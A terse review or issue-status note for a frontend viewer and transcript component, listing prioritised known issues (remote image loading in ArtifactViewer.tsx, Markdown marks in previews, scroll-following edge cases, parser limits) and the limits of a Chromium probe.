- `ArtifactViewer.tsx` loads a remote image for `text/uri-list`, and possibly inside converted DOCX HTML (P3, unverified).
- Plain previews show Markdown marks (P4).
- The transcript does not follow content that grows without a new message (P4, by reading).
- The following can end when the box shrinks just after he scrolls to the end himself, or as a smooth scroll ends (P4, by reading; revision 4's Limit). The round-3 review adds that position matching is exact: a sub-pixel mismatch between the recorded and the actual position falls back to the base's policy, and a first event whose position collides with the record cannot be told from the echo of our own move (P4, by reading).
- A definition line of an agent's text is not shown, and a hard break inside an image's description is dropped by the parser (Limits of the slice and the component).

**Stay as filed:** F332, F278 and F279 (the swallowed failed Ward Room reply; only the reply formatting is repaired), F371, F372 and F373.

**Limits of the Chromium probe (not rows):** Q-5 does not exclude a popup pending from before the click (the fixture creates none); and the lab's copy of the isolation helper differs from the repository's in one line (its `localStorage` read is guarded). #2034 and #1142 stay open.
